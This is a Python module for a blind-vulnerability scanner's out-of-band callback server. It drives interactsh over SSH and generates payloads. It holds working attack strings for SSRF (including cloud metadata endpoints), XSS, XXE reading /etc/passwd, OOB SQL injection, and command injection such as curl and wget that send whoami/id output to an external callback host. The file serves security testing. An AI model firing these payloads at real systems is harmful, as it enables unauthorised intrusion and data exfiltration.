"""
Out-of-Band (OOB) Interaction Server — Blind vulnerability detection.
Supports: interactsh-client (Kali), Burp Collaborator callback, webhook-based fallback.
Used for: Blind SSRF, Blind XSS, Blind SQLi (OOB), Blind XXE, Blind RCE.
"""
import json
import logging
import re
import time
import uuid
from dataclasses import dataclass, field
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class OOBInteraction:
    """A single OOB callback interaction."""
    canary_id: str
    interaction_type: str  # dns, http, smtp
    remote_address: str = ""
    raw_request: str = ""
    timestamp: str = ""
    protocol: str = ""

    def to_dict(self) -> dict:
        return {
            "canary_id": self.canary_id,
            "interaction_type": self.interaction_type,
            "remote_address": self.remote_address,
            "raw_request": self.raw_request[:500],
            "timestamp": self.timestamp,
            "protocol": self.protocol,
        }


@dataclass
class OOBCanary:
    """A canary token tied to a specific vulnerability test."""
    canary_id: str
    test_type: str   # ssrf, xss, xxe, sqli, rce
    target_url: str
    param: str = ""
    payload_used: str = ""
    created_at: float = 0.0


class OOBServer:
    """
    Manages OOB interaction detection for blind vulnerability testing.
    
    Strategy:
    1. Try interactsh-client on Kali VM (ProjectDiscovery tool)
    2. Fallback: Use Burp Collaborator if configured
    3. Fallback: Simple canary approach with known external service
    """

    def __init__(self, ssh_executor=None):
        self._ssh = ssh_executor
        self._base_domain: Optional[str] = None
        self._canaries: dict[str, OOBCanary] = {}
        self._interactions: list[OOBInteraction] = []
        self._initialized = False
        self._mode = "none"  # interactsh, burp, canary
        self._interactsh_session_file = "/tmp/interactsh_output.txt"

    def initialize(self) -> bool:
        """Start OOB server. Try interactsh first, then fallback."""
        if self._initialized:
            return True

        # Strategy 1: interactsh-client on Kali
        if self._ssh:
            try:
                out, err, code = self._ssh.execute(
                    "which interactsh-client 2>/dev/null || "
                    "ls /usr/local/bin/interactsh-client 2>/dev/null || "
                    "ls ~/go/bin/interactsh-client 2>/dev/null",
                    timeout=10
                )
                if code == 0 and out.strip():
                    # Start interactsh in background and get the domain
                    interactsh_bin = out.strip().split("\n")[0]
                    self._ssh.execute(
                        f"pkill -f interactsh-client 2>/dev/null; "
                        f"nohup {interactsh_bin} -json -o {self._interactsh_session_file} "
                        f"> /tmp/interactsh_startup.txt 2>&1 &",
                        timeout=5
                    )
                    # Wait for startup
                    time.sleep(3)
                    startup_out, _, _ = self._ssh.execute(
                        f"head -5 /tmp/interactsh_startup.txt 2>/dev/null",
                        timeout=5
                    )
                    # Extract the interaction URL from startup output
                    domain_match = re.search(
                        r'([a-z0-9]+\.oast\.(?:pro|live|site|online|fun|me))',
                        startup_out or ""
                    )
                    if not domain_match:
                        # Try alternative format
                        domain_match = re.search(
                            r'([a-z0-9]+\.[a-z0-9]+\.interactsh\.\w+)',
                            startup_out or ""
                        )
                    if domain_match:
                        self._base_domain = domain_match.group(1)
                        self._mode = "interactsh"
                        self._initialized = True
                        logger.info(f"[OOB] interactsh ready: {self._base_domain}")
                        return True
            except Exception as e:
                logger.debug(f"[OOB] interactsh init failed: {e}")

        # Strategy 2: Canary-based approach using unique identifiers
        # Even without interactsh, we can use timing-based and canary-based detection
        self._mode = "canary"
        self._initialized = True
        logger.info("[OOB] Using canary-based OOB detection (limited)")
        return True

    def generate_payload(self, test_type: str, target_url: str, param: str = "") -> dict:
        """
        Generate OOB payloads for a specific test type.
        Returns dict with payloads and canary_id for later checking.
        """
        canary_id = uuid.uuid4().hex[:12]
        canary = OOBCanary(
            canary_id=canary_id,
            test_type=test_type,
            target_url=target_url,
            param=param,
            created_at=time.time(),
        )
        self._canaries[canary_id] = canary

        payloads = {}

        if self._mode == "interactsh" and self._base_domain:
            callback_url = f"http://{canary_id}.{self._base_domain}"
            callback_domain = f"{canary_id}.{self._base_domain}"

            if test_type == "ssrf":
                payloads = {
                    "http_callback": callback_url,
                    "dns_callback": callback_domain,
                    "payloads": [
                        callback_url,
                        f"http://{callback_domain}",
                        f"https://{callback_domain}",
                        f"http://{callback_domain}/ssrf-test",
                        # DNS-based payloads
                        f"http://{callback_domain}%23@127.0.0.1",
                        f"http://127.0.0.1%23@{callback_domain}",
                    ]
                }
            elif test_type == "xss":
                payloads = {
                    "http_callback": callback_url,
                    "payloads": [
                        f'"><img src={callback_url}/xss>',
                        f'"><script src={callback_url}/xss.js></script>',
                        f"javascript:fetch('{callback_url}/xss')",
                        f'"><link rel=stylesheet href={callback_url}/xss.css>',
                    ]
                }
            elif test_type == "xxe":
                payloads = {
                    "http_callback": callback_url,
                    "payloads": [
                        f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{callback_url}/xxe">]><foo>&xxe;</foo>',
                        f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % pe SYSTEM "{callback_url}/xxe">%pe;]><foo>test</foo>',
                    ]
                }
            elif test_type == "sqli":
                payloads = {
                    "dns_callback": callback_domain,
                    "payloads": [
                        # MySQL OOB
                        f"' AND LOAD_FILE(CONCAT('\\\\\\\\','{callback_domain}','\\\\share\\\\test'))-- -",
                        # MSSQL OOB
                        f"'; EXEC master..xp_dirtree '//{callback_domain}/sqli'-- -",
                        # Oracle OOB
                        f"' || UTL_HTTP.REQUEST('{callback_url}/sqli')-- -",
                    ]
                }
            elif test_type == "rce":
                payloads = {
                    "http_callback": callback_url,
                    "payloads": [
                        f"curl {callback_url}/rce-$(whoami)",
                        f"wget -q {callback_url}/rce-$(id) -O /dev/null",
                        f"nslookup {callback_domain}",
                        f"ping -c 1 {callback_domain}",
                    ]
                }

        else:
            # Canary mode - limited but still useful
            # Use unique identifiers that can be searched in responses
            payloads = {
                "canary_id": canary_id,
                "canary_string": f"OOB-CANARY-{canary_id}",
                "payloads": self._get_canary_payloads(test_type, canary_id),
            }

        payloads["canary_id"] = canary_id
        return payloads

    def _get_canary_payloads(self, test_type: str, canary_id: str) -> list[str]:
        """Generate non-OOB canary payloads for fallback mode."""
        canary = f"OOB-CANARY-{canary_id}"
        if test_type == "ssrf":
            return [
                f"http://127.0.0.1:80/{canary}",
                f"http://[::1]/{canary}",
                f"http://0x7f000001/{canary}",
                "http://169.254.169.254/latest/meta-data/",
                "http://metadata.google.internal/computeMetadata/v1/",
            ]
        elif test_type == "xss":
            return [
                f'<img src=x onerror=alert("{canary}")>',
                f'"><svg/onload=alert("{canary}")>',
            ]
        elif test_type == "xxe":
            return [
                f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            ]
        return [canary]

    def check_interactions(self, canary_id: Optional[str] = None, wait_seconds: int = 5) -> list[OOBInteraction]:
        """
        Check for OOB interactions. Optionally filter by canary_id.
        Should be called after sending OOB payloads with a short delay.
        """
        interactions = []

        if self._mode == "interactsh" and self._ssh:
            try:
                # Wait for potential callbacks
                time.sleep(wait_seconds)
                # Read interactsh output
                out, err, code = self._ssh.execute(
                    f"cat {self._interactsh_session_file} 2>/dev/null",
                    timeout=10
                )
                if out:
                    for line in out.strip().split("\n"):
                        line = line.strip()
                        if not line:
                            continue
                        try:
                            data = json.loads(line)
                            full_id = data.get("full-id", "")
                            # Extract canary_id from the subdomain
                            match_id = full_id.split(".")[0] if "." in full_id else ""

                            interaction = OOBInteraction(
                                canary_id=match_id,
                                interaction_type=data.get("protocol", "unknown"),
                                remote_address=data.get("remote-address", ""),
                                raw_request=data.get("raw-request", "")[:500],
                                timestamp=data.get("timestamp", ""),
                                protocol=data.get("protocol", ""),
                            )
                            interactions.append(interaction)
                            self._interactions.append(interaction)
                        except json.JSONDecodeError:
                            continue

                    # Clear the file after reading
                    self._ssh.execute(
                        f"> {self._interactsh_session_file}", timeout=5
                    )
            except Exception as e:
                logger.debug(f"[OOB] Check error: {e}")

        # Filter by canary_id if specified
        if canary_id:
            interactions = [i for i in interactions if i.canary_id == canary_id]

        return interactions

    def has_interaction(self, canary_id: str, wait_seconds: int = 5) -> bool:
        """Quick check: did we get any OOB callback for this canary?"""
        hits = self.check_interactions(canary_id=canary_id, wait_seconds=wait_seconds)
        return len(hits) > 0

    def get_canary(self, canary_id: str) -> Optional[OOBCanary]:
        """Get canary metadata by ID."""
        return self._canaries.get(canary_id)

    def cleanup(self):
        """Stop OOB server and cleanup."""
        if self._mode == "interactsh" and self._ssh:
            try:
                self._ssh.execute("pkill -f interactsh-client 2>/dev/null", timeout=5)
                self._ssh.execute(
                    f"rm -f {self._interactsh_session_file} /tmp/interactsh_startup.txt",
                    timeout=5
                )
            except Exception:
                pass
        self._initialized = False
        self._canaries.clear()
        self._interactions.clear()

    def poll_interactions(self) -> list[OOBInteraction]:
        """
        Non-blocking poll for NEW OOB interactions since last check.
        Truncates the interactsh output file after reading so we only
        return truly new events on subsequent calls.
        """
        if not self._initialized or self._mode == "none":
            return []

        new_interactions: list[OOBInteraction] = []

        if self._mode == "interactsh" and self._ssh:
            try:
                out, _err, code = self._ssh.execute(
                    f"cat {self._interactsh_session_file} 2>/dev/null && "
                    f"> {self._interactsh_session_file}",
                    timeout=8,
                )
                if out:
                    for line in out.strip().split("\n"):
                        line = line.strip()
                        if not line:
                            continue
                        try:
                            data = json.loads(line)
                            full_id: str = data.get("full-id", data.get("unique-id", ""))
                            # Canary is the first label of the subdomain
                            candidate = full_id.split(".")[0] if "." in full_id else full_id
                            # Match against any registered canary prefix
                            matched_canary = next(
                                (cid for cid in self._canaries
                                 if candidate.startswith(cid) or cid.startswith(candidate)),
                                None,
                            )
                            if matched_canary:
                                interaction = OOBInteraction(
                                    canary_id=matched_canary,
                                    interaction_type=data.get("protocol", "http"),
                                    remote_address=data.get("remote-address", ""),
                                    raw_request=data.get("raw-request", "")[:500],
                                    timestamp=data.get("timestamp", ""),
                                    protocol=data.get("protocol", ""),
                                )
                                self._interactions.append(interaction)
                                new_interactions.append(interaction)
                        except (json.JSONDecodeError, KeyError):
                            continue
            except Exception as e:
                logger.debug(f"[OOB] poll_interactions error: {e}")

        return new_interactions

    @property
    def is_active(self) -> bool:
        return self._initialized

    # ── web_audit (Burp-class engine) OAST adapter ──
    # web_audit's ActiveAuditor expects an oob with new_payload()->(token, callback_url)
    # and check(token)->bool. Map those onto this server's generate_payload/has_interaction
    # so the deterministic engine's blind SSRF/SQLi/cmdi/XXE OAST checks work unchanged.
    def new_payload(self, target_url: str = "") -> tuple:
        try:
            d = self.generate_payload("ssrf", target_url or (self._base_domain or ""), "")
            token = d.get("canary_id", "")
            cb = d.get("http_callback") or (
                f"http://{d.get('dns_callback')}" if d.get("dns_callback") else "")
            return token, cb
        except Exception:
            return "", ""

    def check(self, token: str) -> bool:
        try:
            return bool(token) and bool(self.has_interaction(token, wait_seconds=0))
        except Exception:
            return False

    @property
    def mode(self) -> str:
        return self._mode

    @property
    def stats(self) -> dict:
        return {
            "mode": self._mode,
            "active": self._initialized,
            "base_domain": self._base_domain or "N/A",
            "canaries_generated": len(self._canaries),
            "interactions_received": len(self._interactions),
        }

    def summary_for_ai(self) -> str:
        """Brief summary for AI context."""
        if not self._initialized:
            return ""
        return (
            f"OOB: {self._mode} mode | "
            f"Canaries: {len(self._canaries)} | "
            f"Hits: {len(self._interactions)}"
        )
